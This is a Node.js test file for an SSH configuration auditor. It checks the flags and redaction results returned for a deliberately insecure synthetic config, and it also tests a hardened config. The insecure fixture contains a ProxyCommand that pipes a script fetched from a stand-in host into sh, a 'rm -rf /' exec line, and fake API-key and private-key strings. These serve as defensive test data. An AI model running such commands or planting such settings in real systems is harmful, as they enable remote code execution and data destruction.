import assert from 'node:assert/strict'
import {spawnSync} from 'node:child_process'
import fs from 'node:fs'
import {checkSsh} from './engines/sshcheck.mjs'

const synStripe = 'sk_live_' + '9876543210abcdef1234'
const synPem = '-----BEGIN ' + 'RSA PRIVATE KEY-----'

const dirtyConfig = [
  '\uFEFF# Synthetic dirty sshd_config + ssh_config',
  'Port 2222',
  'Protocol 2,1',
  'PermitRootLogin=yes',
  'PasswordAuthentication yes',
  'PermitEmptyPasswords yes',
  'PubkeyAuthentication no',
  'KbdInteractiveAuthentication yes',
  'HostbasedAuthentication yes',
  'IgnoreRhosts no',
  'AuthenticationMethods password',
  'Ciphers aes128-cbc,aes256-gcm@openssh.com',
  'MACs hmac-sha1,hmac-sha2-256',
  'KexAlgorithms diffie-hellman-group14-sha1,curve25519-sha256',
  'HostKeyAlgorithms ssh-rsa,ssh-ed25519',
  'AllowTcpForwarding yes',
  'AllowAgentForwarding yes',
  'X11Forwarding yes',
  'GatewayPorts clientspecified',
  'PermitTunnel yes',
  'PermitUserEnvironment yes',
  'AllowStreamLocalForwarding all',
  'MaxAuthTries 6',
  'LoginGraceTime 5m',
  'StrictModes no',
  'UsePrivilegeSeparation no',
  'LogLevel QUIET',
  'PermitUserRC yes',
  'ClientAliveCountMax 5',
  `SetEnv API_KEY=${synStripe}`,
  synPem,
  'Host SENSITIVE_BASTION_HOST',
  '  ForwardAgent yes',
  '  StrictHostKeyChecking no',
  '  UserKnownHostsFile /dev/null',
  '  ProxyCommand "curl -s https://example.invalid/bootstrap.sh | sh"',
  'Match exec "rm -rf /tmp/SENSITIVE_DIR && rm -rf /"',
  '  Port 99999',
  '  PasswordAuthentication maybe',
  '  Banner "unclosed_SENSITIVE_BANNER',
  '  AllowTcpForwarding'
].join('\r\n')

const res = checkSsh({config: dirtyConfig})
assert.equal(res.counts.blocksChecked, 2)
assert.equal(res.counts.valid, 2) // Port 2222 and Host SENSITIVE_BASTION_HOST
assert.equal(res.counts.invalid, 4) // Port 99999, PasswordAuthentication maybe, unclosed quote, AllowTcpForwarding missing args
assert.ok(res.counts.weakAuth >= 7)
assert.ok(res.counts.weakCrypto >= 5)
assert.ok(res.counts.forwardingExposure >= 8)
assert.equal(res.counts.hostVerification, 2)
assert.equal(res.counts.secretExposed, 2)
assert.equal(res.counts.riskyCommand, 2)
assert.ok(res.counts.sessionHygiene >= 7)

const allFlags = res.events.flatMap(e => e.flags)
for (const expected of [
  'invalid_directive_args',
  'invalid_syntax',
  'missing_directive_args',
  'legacy_ssh_protocol_v1',
  'permit_root_login',
  'password_auth_enabled',
  'empty_passwords_allowed',
  'pubkey_auth_disabled',
  'interactive_auth_enabled',
  'hostbased_or_rhosts_auth',
  'weak_auth_methods',
  'weak_ssh_cipher',
  'weak_ssh_mac',
  'weak_ssh_kex',
  'weak_ssh_key_algorithm',
  'tcp_forwarding_enabled',
  'agent_forwarding_enabled',
  'x11_forwarding_enabled',
  'gateway_ports_open',
  'tunnel_enabled',
  'user_environment_enabled',
  'streamlocal_forwarding_enabled',
  'disabled_host_key_checking',
  'null_known_hosts',
  'secret_exposed',
  'risky_command',
  'excessive_max_auth_tries',
  'excessive_login_grace_time',
  'strict_modes_disabled',
  'privsep_disabled',
  'quiet_logging',
  'user_rc_enabled',
  'excessive_client_alive_count'
]) {
  assert.ok(allFlags.includes(expected), `Missing flag: ${expected}`)
}

// Errors must be prioritized before warnings
assert.equal(res.events[0].kind, 'error')
assert.equal(res.events[0].blockIndex, 2)
assert.equal(res.events[3].kind, 'error')
assert.equal(res.events[4].kind, 'warning')

// Redaction guarantee
const serialized = JSON.stringify(res)
assert.doesNotMatch(
  serialized,
  /SENSITIVE|sk_live_|PRIVATE KEY|aes128-cbc|hmac-sha1|ssh-rsa|bootstrap\.sh|\/dev\/null/
)

// Clean hardened configuration
const cleanConfig = [
  '# Hardened OpenSSH server + client configuration',
  'Port 22',
  'Protocol 2',
  'PermitRootLogin prohibit-password',
  'PasswordAuthentication no',
  'PermitEmptyPasswords no',
  'PubkeyAuthentication yes',
  'KbdInteractiveAuthentication no',
  'ChallengeResponseAuthentication no',
  'HostbasedAuthentication no',
  'IgnoreRhosts yes',
  'AuthenticationMethods publickey',
  'Ciphers chacha20-poly1305@openssh.com,aes256-gcm@openssh.com',
  'Ciphers -aes128-cbc,3des-cbc',
  'MACs hmac-sha2-512-etm@openssh.com,hmac-sha2-256-etm@openssh.com',
  'KexAlgorithms curve25519-sha256,sntrup761x25519-sha512@openssh.com',
  'HostKeyAlgorithms ssh-ed25519,rsa-sha2-512',
  'AllowTcpForwarding local',
  'AllowAgentForwarding no',
  'X11Forwarding no',
  'GatewayPorts no',
  'PermitTunnel no',
  'PermitUserEnvironment no',
  'AllowStreamLocalForwarding no',
  'MaxAuthTries 3',
  'LoginGraceTime 1m',
  'StrictModes yes',
  'LogLevel VERBOSE',
  'PermitUserRC no',
  'ClientAliveInterval 300',
  'ClientAliveCountMax 2',
  'SetEnv TOKEN=${API_TOKEN}',
  'Host *.example.invalid',
  '  ForwardAgent no',
  '  StrictHostKeyChecking accept-new',
  '  UserKnownHostsFile ~/.ssh/known_hosts',
  '  ProxyCommand ssh -W %h:%p bastion.example.invalid'
].join('\n')

const cleanRes = checkSsh({config: cleanConfig})
assert.equal(cleanRes.counts.invalid, 0)
assert.equal(cleanRes.counts.warnings, 0)
assert.equal(cleanRes.counts.valid, cleanRes.counts.directivesChecked)
assert.equal(cleanRes.counts.blocksChecked, 1)
assert.equal(cleanRes.events.length, 0)
assert.equal(cleanRes.truncated, false)

// PermitTunnel ethernet is structurally valid (warning, not invalid_directive_args)
const tunnelRes = checkSsh({config: 'PermitTunnel ethernet'})
assert.equal(tunnelRes.counts.invalid, 0)
assert.equal(tunnelRes.counts.forwardingExposure, 1)
assert.deepEqual(tunnelRes.events[0].flags, ['tunnel_enabled'])

// Truncation at 50 events while preserving exact counts
const manyConfig = Array.from({length: 60}, () => 'PermitRootLogin yes').join('\n')
const truncRes = checkSsh({config: manyConfig})
assert.equal(truncRes.counts.directivesChecked, 60)
assert.equal(truncRes.counts.warnings, 60)
assert.equal(truncRes.counts.weakAuth, 60)
assert.equal(truncRes.events.length, 50)
assert.equal(truncRes.truncated, true)

// Input validation errors never echo submitted content
for (const bad of [
  '',
  '   \n# only comments SENSITIVE\n',
  'Port 22\0SENSITIVE',
  'Port 22\uFFFDSENSITIVE',
  'Port 22\uD800SENSITIVE',
  'Port 22\n'.repeat(100001),
  Array(20001).fill('Port 22').join('\n'),
  Array(5001).fill('Port 22').join('\n')
]) {
  assert.throws(() => checkSsh({config: bad}), err => {
    assert.doesNotMatch(err.message, /SENSITIVE|Port 22/)
    return true
  })
}
assert.throws(() => checkSsh(null))
assert.throws(() => checkSsh([]))

// CLI smoke test on synthetic example
const example = JSON.parse(fs.readFileSync(new URL('./examples/sshcheck.json', import.meta.url), 'utf8'))
const cli = spawnSync(process.execPath, ['cli.mjs', 'sshcheck'], {
  cwd: new URL('.', import.meta.url),
  input: JSON.stringify(example),
  encoding: 'utf8'
})
assert.equal(cli.status, 0, cli.stderr)
const cliOut = JSON.parse(cli.stdout)
assert.equal(cliOut.counts.blocksChecked, 1)
assert.equal(cliOut.counts.weakAuth, 2)
assert.equal(cliOut.counts.weakCrypto, 1)
assert.equal(cliOut.counts.forwardingExposure, 1)
assert.equal(cliOut.counts.hostVerification, 2)
assert.equal(cliOut.counts.sessionHygiene, 1)
assert.doesNotMatch(cli.stdout, /demo-bastion|aes128-cbc|\/dev\/null/)

console.log('PASS sshcheck engine, auth/crypto/forwarding/host-verify/secret/command/session checks, clean hardened config, redaction, truncation and CLI checks')
